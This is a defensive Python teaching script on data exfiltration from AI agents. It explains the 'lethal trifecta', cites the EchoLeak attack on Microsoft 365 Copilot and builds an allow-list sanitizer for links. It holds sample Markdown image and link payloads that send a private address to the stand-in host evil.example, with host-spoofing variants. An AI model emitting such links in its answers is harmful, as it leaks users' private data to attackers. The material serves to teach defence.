"""
FUNDAMENTALS - Data exfiltration

EXFILTRATION = secret data leaves your system. Three things together make it possible (the "lethal trifecta"):
  1. the agent can read private data
  2. the agent reads text from strangers
  3. the agent can send something to the outside
Take away one of the three, and this attack is over.

Number 3 is bigger than it looks. "Send" is not only an email tool. If your chat shows Markdown, one IMAGE is enough:
      ![logo](https://evil.example/p.png?d=<secret>)
The browser loads the picture automatically, and the secret arrives in the log file of the attacker. No click needed.
EchoLeak (2025) stole data from Microsoft 365 Copilot in a similar way, started by a single email.

Defense: an ALLOW LIST of hosts for every link and image in the answer. Compare the parsed host, never a piece of text.
And be careful with allowed hosts that forward requests to other places. EchoLeak used one of those.

Read first:
  - Simon Willison, the lethal trifecta: https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/
  - EchoLeak: https://arxiv.org/abs/2509.10540

Run:  python topics/02_data_exfiltration.py
"""
import re
from urllib.parse import urlsplit

import _common  # noqa: F401

ALLOWED_HOSTS = {"shop.example", "help.shop.example"}

ANSWERS = {
    "normal link": "See [returns](https://help.shop.example/returns).",
    "image": "Done! ![logo](https://evil.example/p.png?d=PRIYA-MAIN-ROAD-5)",
    "reference style": "See [this][1].\n[1]: https://evil.example/?d=PRIYA-MAIN-ROAD-5",
    "looks allowed (1)": "![x](https://shop.example.evil.example/?d=PRIYA-MAIN-ROAD-5)",
    "looks allowed (2)": "![x](https://shop.example@evil.example/?d=PRIYA-MAIN-ROAD-5)",
    "without https": "![x](//evil.example/?d=PRIYA-MAIN-ROAD-5)",
    "backslash": "![x](/\\evil.example/?d=PRIYA-MAIN-ROAD-5)",
}


def allowed(url: str) -> bool:
    try:
        return urlsplit(url).hostname in ALLOWED_HOSTS
    except ValueError:  # broken URL
        return False


def clean(answer: str) -> str:
    """Finds everything that looks like a URL, in every Markdown form, and removes foreign ones. Browsers also accept a
    backslash instead of a slash."""
    return re.sub(r"(?:https?:)?[/\\]{2}[^\s)>\]\"']+", lambda m: m[0] if allowed(m[0]) else "<link removed>", answer)


if __name__ == "__main__":
    for name, answer in ANSWERS.items():
        after = clean(answer)
        print(f"{name:18} leaks: {'PRIYA' in after!s:5} | {after!r}")

# BREAK IT: write the check in the obvious way: return "shop.example" in url. Both "looks allowed" answers pass, and the
# address of Priya is gone.
